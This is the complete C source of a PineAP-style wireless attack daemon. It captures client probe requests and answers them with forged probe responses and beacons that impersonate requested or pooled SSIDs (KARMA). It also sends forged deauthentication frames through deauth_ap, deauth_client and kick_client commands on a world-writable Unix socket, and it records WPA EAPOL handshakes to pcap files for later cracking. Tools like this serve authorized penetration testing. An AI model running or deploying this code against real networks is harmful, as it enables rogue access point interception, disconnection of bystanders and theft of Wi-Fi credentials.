/* pineapd.c - PineAP engine: probe capture, impersonation, deauth, handshakes
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
#include "app.h"
#include "wifi.h"

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <pthread.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <sys/un.h>
#include <time.h>

#define SOCK_PATH "/var/run/pineapd.sock"
#define MAX_CLIENTS 512
#define MAX_POOL 256

typedef struct {
    char mac[18];
    char bssid[18];
    char ssid[33];
    int signal;
    long long first_seen, last_seen;
    int broadcast_probes, direct_probes;
    int assoc;
} pclient;

static pthread_mutex_t g_mtx = PTHREAD_MUTEX_INITIALIZER;
static pclient g_clients[MAX_CLIENTS];
static int g_nclients;
static int g_running = 1;
static int g_stop;

/* config (reloaded from UCI) */
static char g_iface[32] = "wlan1mon";
static char g_pineap_mac[18] = "00:11:22:33:44:55";
static int g_channel = 11;
static int g_karma, g_beacon_resp, g_bcast_pool, g_bcast_random, g_capture_ssids;
static int g_logging, g_connect_notif, g_disconnect_notif;
static int g_mac_filter_white, g_ssid_filter_white;
static int g_evil_hs;
static char g_handshakes[PATH_MAX] = MK7_HANDSHAKES;

/* runtime */
static int g_sock_fd = -1;
static int g_raw_fd = -1;
static char g_hs_bssid[18];
static char g_hs_path[PATH_MAX];
static FILE *g_hs_pcap;
static int g_hs_mask;
static int g_hs_running;
static int g_hs_running_flag;

static void load_config(void)
{
    uci_package *p = uci_load("pineap");
    const char *v;
    if ((v = uci_get(p, "@config[0]", "pineap_interface")) && *v)
        snprintf(g_iface, sizeof(g_iface), "%s", v);
    if ((v = uci_get(p, "@config[0]", "pineap_mac")) && *v)
        snprintf(g_pineap_mac, sizeof(g_pineap_mac), "%s", v);
    if ((v = uci_get(p, "@config[0]", "ap_channel"))) g_channel = atoi(v);
    /* Prefer the channel the management AP is actually using. */
    if (!is_mock()) {
        char *out = NULL;
        run_shell("iw dev wlan0 info 2>/dev/null", &out, NULL, 4000);
        if (out) {
            char *c = strstr(out, "channel ");
            if (c) {
                int ch = atoi(c + 8);
                if (ch > 0) g_channel = ch;
            }
            free(out);
        }
    }
    if (g_channel <= 0) g_channel = 11;
    g_karma = uci_getb(p, "@config[0]", "karma", 0);
    g_beacon_resp = uci_getb(p, "@config[0]", "beacon_responses", 0);
    g_bcast_pool = uci_getb(p, "@config[0]", "broadcast_ssid_pool", 0);
    g_bcast_random = uci_getb(p, "@config[0]", "broadcast_ssid_pool_random", 0);
    g_capture_ssids = uci_getb(p, "@config[0]", "capture_ssids", 0);
    g_logging = uci_getb(p, "@config[0]", "logging", 0);
    g_connect_notif = uci_getb(p, "@config[0]", "connect_notifications", 0);
    g_disconnect_notif = uci_getb(p, "@config[0]", "disconnect_notifications", 0);
    g_mac_filter_white = str_ieq(uci_get(p, "@config[0]", "mac_filter"), "white");
    g_ssid_filter_white = str_ieq(uci_get(p, "@config[0]", "ssid_filter"), "white");
    g_evil_hs = uci_getb(p, "@config[0]", "evil_ap_handshakes", 1);
    if ((v = uci_get(p, "@config[0]", "handshakes_path")) && *v)
        snprintf(g_handshakes, sizeof(g_handshakes), "%s", v);
    uci_free(p);
    mkdir_p(rooted(g_handshakes), 0755);
}

static void pineap_log(const char *type, const char *mac, const char *ssid)
{
    if (!g_logging) return;
    char ts[64];
    time_t t = now_sec();
    struct tm tm;
    gmtime_r(&t, &tm);
    strftime(ts, sizeof(ts), "%Y-%m-%dT%H:%M:%SZ", &tm);
    buf_t b; buf_init(&b);
    buf_printf(&b, "{\"ts\":\"%s\",\"type\":\"%s\",\"mac\":\"%s\",\"ssid\":\"%s\"}\n",
               ts, type, mac ? mac : "", ssid ? ssid : "");
    char *path = xstrdup(rooted("/var/log/pineap.log"));
    mkdir_p(rooted("/var/log"), 0755);
    append_file(path, b.data, b.len);
    free(path);
    buf_free(&b);
}

static int filter_has(const char *kind, const char *value)
{
    char **v = NULL;
    int n = 0;
    store_filter_list(kind, &v, &n);
    int found = 0;
    for (int i = 0; i < n; i++) {
        if (str_ieq(v[i], value)) found = 1;
        free(v[i]);
    }
    free(v);
    return found;
}

static int client_allowed(const char *mac, const char *ssid)
{
    int m = filter_has("mac", mac);
    if (g_mac_filter_white ? !m : m) return 0;
    if (ssid && *ssid) {
        int s = filter_has("ssid", ssid);
        if (g_ssid_filter_white ? !s : s) return 0;
    }
    return 1;
}

static pclient *client_lookup(const char *mac, int create)
{
    for (int i = 0; i < g_nclients; i++)
        if (str_ieq(g_clients[i].mac, mac)) return &g_clients[i];
    if (!create || g_nclients >= MAX_CLIENTS) return NULL;
    pclient *c = &g_clients[g_nclients++];
    memset(c, 0, sizeof(*c));
    snprintf(c->mac, sizeof(c->mac), "%s", mac);
    c->first_seen = c->last_seen = now_sec();
    return c;
}

static jval *clients_arr(void)
{
    jval *arr = json_arr();
    pthread_mutex_lock(&g_mtx);
    for (int i = 0; i < g_nclients; i++) {
        jval *o = json_obj();
        json_obj_setstr(o, "client_mac", g_clients[i].mac);
        json_obj_setstr(o, "mac", g_clients[i].mac);
        json_obj_setstr(o, "client_bssid", g_clients[i].bssid);
        json_obj_setstr(o, "bssid", g_clients[i].bssid);
        json_obj_setstr(o, "client_ssid", g_clients[i].ssid);
        json_obj_setstr(o, "ssid", g_clients[i].ssid);
        json_obj_setint(o, "signal", g_clients[i].signal);
        json_obj_setint(o, "first_seen", g_clients[i].first_seen);
        json_obj_setint(o, "last_seen", g_clients[i].last_seen);
        json_obj_setint(o, "broadcast_probes", g_clients[i].broadcast_probes);
        json_obj_setint(o, "direct_probes", g_clients[i].direct_probes);
        json_obj_setbool(o, "associated", g_clients[i].assoc);
        json_arr_add(arr, o);
    }
    pthread_mutex_unlock(&g_mtx);
    return arr;
}

int pineapd_clients_count(void)
{
    return g_nclients;
}

/* ---------------- injection ---------------- */
static long long g_tx_ok, g_tx_err;
static void send_frame(const unsigned char *frame, size_t len)
{
    if (g_raw_fd < 0) return;
    if (wifi_inject_chan(g_raw_fd, frame, len, g_channel)) g_tx_err++;
    else g_tx_ok++;
}

static void send_probe_resp(const unsigned char *dst, const char *ssid)
{
    unsigned char bssid[6];
    unsigned char frame[256];
    if (wifi_mac_parse(g_pineap_mac, bssid)) {
        /* derive a stable BSSID for the impersonated SSID */
        unsigned h = 2166136261u;
        for (const char *p = ssid; *p; p++) h = (h ^ (unsigned char)*p) * 16777619u;
        bssid[0] = 0x02;
        bssid[1] = (unsigned char)(h >> 24);
        bssid[2] = (unsigned char)(h >> 16);
        bssid[3] = (unsigned char)(h >> 8);
        bssid[4] = (unsigned char)h;
        bssid[5] = (unsigned char)(h >> 4);
    }
    size_t n = wifi_build_probe_resp(frame, dst, bssid, ssid, g_channel);
    send_frame(frame, n);
}

static void send_beacon(const char *ssid)
{
    unsigned char bssid[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
    unsigned char frame[256];
    unsigned h = 2166136261u;
    for (const char *p = ssid; *p; p++) h = (h ^ (unsigned char)*p) * 16777619u;
    bssid[1] = (unsigned char)(h >> 24);
    bssid[2] = (unsigned char)(h >> 16);
    bssid[3] = (unsigned char)(h >> 8);
    bssid[4] = (unsigned char)h;
    bssid[5] = (unsigned char)(h >> 4);
    size_t n = wifi_build_beacon(frame, bssid, ssid, g_channel);
    send_frame(frame, n);
}

static void send_deauth(const char *dst, const char *bssid, int count)
{
    unsigned char d[6], b[6], frame[32];
    if (wifi_mac_parse(dst, d)) return;
    if (wifi_mac_parse(bssid, b)) return;
    for (int i = 0; i < count; i++) {
        size_t n = wifi_build_deauth(frame, d, b, 7);
        send_frame(frame, n);
        usleep(20000);
    }
}

/* ---------------- handshake capture ---------------- */
static void hs_write_meta(const char *client, int mask)
{
    char meta[PATH_MAX + 8];
    snprintf(meta, sizeof(meta), "%s.json", g_hs_path);
    jval *o = json_obj();
    json_obj_setstr(o, "bssid", g_hs_bssid);
    json_obj_setstr(o, "client", client ? client : "");
    json_obj_setint(o, "part_mask", mask);
    json_obj_setstr(o, "type", mask == 15 ? "full" : "partial");
    char *s = json_dump(o);
    json_free(o);
    char *p = xstrdup(rooted(meta));
    write_file(p, s, strlen(s));
    free(p);
    free(s);
}

static void hs_start(const char *bssid, const char *ssid, int channel)
{
    snprintf(g_hs_bssid, sizeof(g_hs_bssid), "%s", bssid);
    const char *name = (ssid && *ssid) ? ssid : "hidden";
    size_t hn = strlen(g_handshakes), bn = strlen(bssid), sn = strlen(name);
    size_t need = hn + 1 + bn + 1 + sn + 5 + 1;
    if (need <= sizeof(g_hs_path)) {
        char *w = g_hs_path;
        memcpy(w, g_handshakes, hn); w += hn;
        *w++ = '/';
        memcpy(w, bssid, bn); w += bn;
        *w++ = '_';
        memcpy(w, name, sn); w += sn;
        memcpy(w, ".pcap", 5); w += 5;
        *w = 0;
    } else {
        g_hs_path[0] = 0;
    }
    if (g_hs_pcap) { fclose(g_hs_pcap); g_hs_pcap = NULL; }
    if (!is_mock()) {
        char *p = xstrdup(rooted(g_hs_path));
        mkdir_p(rooted(g_handshakes), 0755);
        g_hs_pcap = fopen(p, "wb");
        if (g_hs_pcap) {
            unsigned char h[24] = {0xd4,0xc3,0xb2,0xa1, 2,0, 4,0, 0,0,0,0, 0,0,0,0,
                                   0xff,0xff, 0x7f,0x00, 0,0,0,0};
            fwrite(h, 1, sizeof(h), g_hs_pcap);
            fflush(g_hs_pcap);
        }
        free(p);
    }
    g_hs_mask = 0;
    g_hs_running = g_hs_running_flag = 1;
    hs_write_meta(NULL, 0);
    if (channel > 0) wifi_set_channel(g_iface, channel);
    LOGI("handshake capture started for %s", bssid);
}

static void hs_stop(void)
{
    if (g_hs_pcap) { fclose(g_hs_pcap); g_hs_pcap = NULL; }
    g_hs_running = g_hs_running_flag = 0;
    g_hs_bssid[0] = 0;
}

static const char *mac_of(const unsigned char *frame, size_t off)
{
    static char mac[18];
    memset(mac, 0, sizeof(mac));
    if (off + 16 <= 4096) {
        char b[18];
        wifi_mac_str(frame + off + 10, b);
        snprintf(mac, sizeof(mac), "%s", b);
    }
    return mac;
}

static void hs_eapol(const unsigned char *frame, size_t len)
{
    if (!g_hs_pcap) return;
    /* pcap record */
    struct timeval tv;
    gettimeofday(&tv, NULL);
    unsigned char rec[16];
    uint32_t s = (uint32_t)tv.tv_sec, us = (uint32_t)tv.tv_usec, incl = (uint32_t)len;
    memcpy(rec, &s, 4); memcpy(rec + 4, &us, 4);
    memcpy(rec + 8, &incl, 4); memcpy(rec + 12, &incl, 4);
    fwrite(rec, 1, 16, g_hs_pcap);
    fwrite(frame, 1, len, g_hs_pcap);
    fflush(g_hs_pcap);
    /* classify EAPOL key message */
    size_t off = 0;
    if (len > 4 && frame[0] == 0 && frame[1] == 0) {
        off = (size_t)frame[2] | ((size_t)frame[3] << 8);
    }
    if (off + 24 + 8 + 4 + 2 > len) return;
    const unsigned char *eapol = frame + off + 24;
    size_t elen = len - off - 24;
    /* skip LLC/SNAP */
    if (elen > 8 && eapol[6] == 0x88 && eapol[7] == 0x8e) { eapol += 8; elen -= 8; }
    if (elen < 7 || eapol[1] != 3) return;
    unsigned info = (unsigned)eapol[5] | ((unsigned)eapol[6] << 8);
    int ack = (info & 0x0080) ? 1 : 0;
    int mic = (info & 0x0100) ? 1 : 0;
    int bit = 0;
    if (ack && !mic) bit = 0;        /* M1 */
    else if (!ack && mic) bit = 1;   /* M2 / M4 */
    else if (ack && mic) bit = 2;    /* M3 */
    const char *client = mac_of(frame, off);
    if (!(g_hs_mask & (1 << bit))) {
        g_hs_mask |= 1 << bit;
        int scan_id = 0;
        store_scan_current(&scan_id);
        store_handshake_add(scan_id, g_hs_bssid, client, g_hs_mask, 1);
        hs_write_meta(client, g_hs_mask);
    }
    if (g_hs_mask == 0x7) {
        /* full EAPOL exchange captured; keep the pcap and stop */
        LOGI("handshake for %s complete (mask %x)", g_hs_bssid, g_hs_mask);
        notify("PineAP", 4, "Handshake captured for %s", g_hs_bssid);
        if (g_hs_pcap) { fclose(g_hs_pcap); g_hs_pcap = NULL; }
        g_hs_running = 0;
    }
}

/* ---------------- capture loop ---------------- */
static void handle_frame(const unsigned char *buf, size_t n)
{
    wifi_frame f;
    if (wifi_parse(buf, n, &f)) return;
    char mac[18], bssid[18];
    if (f.type == 0 && f.subtype == 4) {
        wifi_mac_str(f.addr2, mac);
        if (!client_allowed(mac, f.ssid)) return;
        pthread_mutex_lock(&g_mtx);
        pclient *c = client_lookup(mac, 1);
        if (c) {
            int direct = f.has_ssid && f.ssid_len > 0;
            if (direct) c->direct_probes++; else c->broadcast_probes++;
            c->signal = f.signal;
            c->last_seen = now_sec();
            if (direct) snprintf(c->ssid, sizeof(c->ssid), "%s", f.ssid);
        }
        pthread_mutex_unlock(&g_mtx);
        pineap_log("probe", mac, f.ssid);
        if (g_capture_ssids && f.has_ssid && f.ssid_len > 0)
            store_ssid_add(f.ssid, 0);
        if (g_karma || g_beacon_resp) {
            if (f.has_ssid && f.ssid_len > 0) {
                send_probe_resp(f.addr2, f.ssid);
            } else if (g_bcast_pool) {
                char **v = NULL; int np = 0;
                store_ssid_list(&v, &np);
                for (int i = 0; i < np; i++) {
                    send_probe_resp(f.addr2, v[i]);
                    free(v[i]);
                }
                free(v);
            }
        }
    } else if (f.type == 0 && f.subtype == 0) {
        wifi_mac_str(f.addr2, mac);
        wifi_mac_str(f.addr3, bssid);
        pthread_mutex_lock(&g_mtx);
        pclient *c = client_lookup(mac, 1);
        if (c) {
            snprintf(c->bssid, sizeof(c->bssid), "%s", bssid);
            c->assoc = 1;
            c->last_seen = now_sec();
        }
        pthread_mutex_unlock(&g_mtx);
        if (g_connect_notif) notify("PineAP", 4, "Client %s connected", mac);
        pineap_log("assoc", mac, f.ssid);
    } else if (f.type == 0 && (f.subtype == 10 || f.subtype == 12)) {
        wifi_mac_str(f.addr2, mac);
        pthread_mutex_lock(&g_mtx);
        pclient *c = client_lookup(mac, 0);
        if (c) { c->assoc = 0; c->last_seen = now_sec(); }
        pthread_mutex_unlock(&g_mtx);
        if (g_disconnect_notif) notify("PineAP", 4, "Client %s disconnected", mac);
        pineap_log("deauth", mac, "");
    } else if (f.has_eapol && g_hs_running) {
        wifi_mac_str(f.addr3, bssid);
        if (!strcmp(bssid, g_hs_bssid) || !strcmp(bssid, "ff:ff:ff:ff:ff:ff"))
            hs_eapol(buf, n);
    }
}

static void *capture_thread(void *arg)
{
    (void)arg;
    if (!is_mock()) {
        if (!if_nametoindex(g_iface)) {
            char *cmd = xasprintf("iw dev %s interface add %s type monitor 2>/dev/null",
                                  "wlan1", g_iface);
            run_shell_quiet(cmd);
            free(cmd);
        }
        char *up = xasprintf("ifconfig %s up 2>/dev/null", g_iface);
        run_shell_quiet(up);
        free(up);
        wifi_set_channel(g_iface, g_channel);
        g_raw_fd = wifi_open_monitor(g_iface);
        if (g_raw_fd < 0) LOGE("pineapd: cannot open %s: %s", g_iface, strerror(errno));
    }
    long long last_pool_beacon = 0;
    while (!g_stop) {
        long long now = now_ms();
        if (g_bcast_pool && now - last_pool_beacon > 1000) {
            last_pool_beacon = now;
            char **v = NULL; int np = 0;
            store_ssid_list(&v, &np);
            for (int i = 0; i < np; i++) {
                int idx = g_bcast_random ? (int)(rand() % np) : i;
                send_beacon(v[idx]);
                if (!g_bcast_random) break;
                free(v[idx]);
                v[idx] = NULL;
            }
            for (int i = 0; i < np; i++) free(v[i]);
            free(v);
            if (np) LOGI("pineapd: beacon round ssids=%d tx_ok=%lld tx_err=%lld", np, g_tx_ok, g_tx_err);
        }
        if (g_raw_fd < 0) {
            struct timespec ts = {0, 200 * 1000 * 1000};
            nanosleep(&ts, NULL);
            continue;
        }
        unsigned char buf[8192];
        ssize_t n = recv(g_raw_fd, buf, sizeof(buf), 0);
        if (n > 0) handle_frame(buf, (size_t)n);
        else if (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR) {
            usleep(100000);
        }
    }
    return NULL;
}

/* ---------------- command socket ---------------- */
static char *cmd_handle(const char *line)
{
    jval *req = json_parse_str(line);
    if (!req) return xstrdup("{\"error\":\"bad json\"}\n");
    const char *cmd = json_gets(req, "cmd", "");
    jval *args = json_get(req, "args");
    jval *out = json_obj();
    json_obj_setbool(out, "ok", 1);
    if (!strcmp(cmd, "status")) {
        json_obj_setbool(out, "running", g_running);
        json_obj_setint(out, "clients", g_nclients);
        json_obj_setbool(out, "captureRunning", g_hs_running);
        json_obj_setstr(out, "bssid", g_hs_bssid);
        json_obj_setstr(out, "interface", g_iface);
        json_obj_setint(out, "channel", g_channel);
        json_obj_setint(out, "tx_ok", g_tx_ok);
        json_obj_setint(out, "tx_err", g_tx_err);
    } else if (!strcmp(cmd, "clients")) {
        json_obj_set(out, "clients", clients_arr());
    } else if (!strcmp(cmd, "add_ssid")) {
        const char *ssid = args ? json_gets(args, "ssid", "") : "";
        if (*ssid) store_ssid_add(ssid, 0);
    } else if (!strcmp(cmd, "del_ssid")) {
        const char *ssid = args ? json_gets(args, "ssid", "") : "";
        if (*ssid) store_ssid_del(ssid);
    } else if (!strcmp(cmd, "clear_ssids")) {
        store_ssid_clear();
    } else if (!strcmp(cmd, "add_filter")) {
        const char *ssid = args ? json_gets(args, "ssid", NULL) : NULL;
        const char *mac = args ? json_gets(args, "mac", NULL) : NULL;
        if (ssid) store_filter_add("ssid", ssid);
        if (mac) store_filter_add("mac", mac);
    } else if (!strcmp(cmd, "del_filter")) {
        const char *ssid = args ? json_gets(args, "ssid", NULL) : NULL;
        const char *mac = args ? json_gets(args, "mac", NULL) : NULL;
        if (ssid) store_filter_del("ssid", ssid);
        if (mac) store_filter_del("mac", mac);
    } else if (!strcmp(cmd, "reload_config")) {
        load_config();
    } else if (!strcmp(cmd, "deauth_ap")) {
        const char *bssid = args ? json_gets(args, "bssid", "") : "";
        int channel = args ? (int)json_geti(args, "channel", 0) : 0;
        int mult = args ? (int)json_geti(args, "multiplier", 5) : 5;
        if (channel > 0) wifi_set_channel(g_iface, channel);
        jval *cl = args ? json_get(args, "clients") : NULL;
        if (cl && cl->t == JARR) {
            for (size_t i = 0; i < cl->u.a.n; i++) {
                jval *e = cl->u.a.v[i];
                const char *m = e->t == JSTR ? e->u.s : json_gets(e, "mac", "");
                send_deauth(m, bssid, mult);
            }
        }
        if (channel > 0) wifi_set_channel(g_iface, g_channel);
    } else if (!strcmp(cmd, "deauth_client")) {
        const char *bssid = args ? json_gets(args, "bssid", "") : "";
        const char *mac = args ? json_gets(args, "mac", "") : "";
        int channel = args ? (int)json_geti(args, "channel", 0) : 0;
        int mult = args ? (int)json_geti(args, "multiplier", 5) : 5;
        if (channel > 0) wifi_set_channel(g_iface, channel);
        send_deauth(mac, bssid, mult);
        if (channel > 0) wifi_set_channel(g_iface, g_channel);
    } else if (!strcmp(cmd, "kick_client")) {
        const char *mac = args ? json_gets(args, "mac", "") : "";
        pthread_mutex_lock(&g_mtx);
        pclient *c = client_lookup(mac, 0);
        char bssid[18] = "";
        if (c && *c->bssid) snprintf(bssid, sizeof(bssid), "%s", c->bssid);
        pthread_mutex_unlock(&g_mtx);
        if (*bssid) send_deauth(mac, bssid, 5);
    } else if (!strcmp(cmd, "handshake_start")) {
        const char *bssid = args ? json_gets(args, "bssid", "") : "";
        const char *ssid = args ? json_gets(args, "ssid", "") : "";
        int channel = args ? (int)json_geti(args, "channel", 0) : 0;
        hs_start(bssid, ssid, channel);
    } else if (!strcmp(cmd, "handshake_stop")) {
        hs_stop();
    } else if (!strcmp(cmd, "handshake_status")) {
        json_obj_setbool(out, "captureRunning", g_hs_running);
        json_obj_setstr(out, "bssid", g_hs_bssid);
        json_obj_setint(out, "mask", g_hs_mask);
    } else if (!strcmp(cmd, "stop")) {
        g_stop = 1;
        json_free(req);
        return xstrdup("{\"ok\":true}\n");
    } else {
        json_obj_setbool(out, "ok", 0);
        json_obj_setstr(out, "error", "unknown command");
    }
    json_free(req);
    char *s = json_dump(out);
    json_free(out);
    char *r = xasprintf("%s\n", s);
    free(s);
    return r;
}

static void *conn_thread(void *arg)
{
    int fd = (int)(intptr_t)arg;
    char line[65536];
    size_t n = 0;
    for (;;) {
        char c;
        ssize_t r = read(fd, &c, 1);
        if (r <= 0) break;
        if (c == '\n') {
            line[n] = 0;
            char *resp = cmd_handle(line);
            size_t l = strlen(resp);
            if (write(fd, resp, l) < 0) { free(resp); break; }
            free(resp);
            n = 0;
            if (g_stop) break;
        } else {
            if (n + 1 < sizeof(line)) line[n++] = c;
        }
    }
    close(fd);
    return NULL;
}

int pineapd_main(void)
{
    log_init("pineapd");
    signal(SIGPIPE, SIG_IGN);
    load_config();
    if (store_init()) return 1;
    srand((unsigned)time(NULL));
    unlink(rooted(SOCK_PATH));
    mkdir_p(rooted("/var/run"), 0755);
    g_sock_fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (g_sock_fd < 0) { LOGE("socket: %s", strerror(errno)); return 1; }
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    snprintf(sa.sun_path, sizeof(sa.sun_path), "%s", rooted(SOCK_PATH));
    if (bind(g_sock_fd, (struct sockaddr *)&sa, sizeof(sa))) {
        LOGE("bind %s: %s", sa.sun_path, strerror(errno));
        return 1;
    }
    chmod(sa.sun_path, 0666);
    listen(g_sock_fd, 8);
    pthread_t cap;
    pthread_create(&cap, NULL, capture_thread, NULL);
    LOGI("pineapd started on %s (iface %s, channel %d)", SOCK_PATH, g_iface, g_channel);
    while (!g_stop) {
        int fd = accept(g_sock_fd, NULL, NULL);
        if (fd < 0) { if (errno == EINTR) continue; break; }
        pthread_t th;
        pthread_attr_t attr;
        pthread_attr_init(&attr);
        pthread_attr_setdetachstate(&attr, PTHREAD_CREATE_DETACHED);
        pthread_create(&th, &attr, conn_thread, (void *)(intptr_t)fd);
        pthread_attr_destroy(&attr);
    }
    g_stop = 1;
    pthread_join(cap, NULL);
    if (g_raw_fd >= 0) close(g_raw_fd);
    hs_stop();
    unlink(sa.sun_path);
    close(g_sock_fd);
    store_shutdown();
    return 0;
}
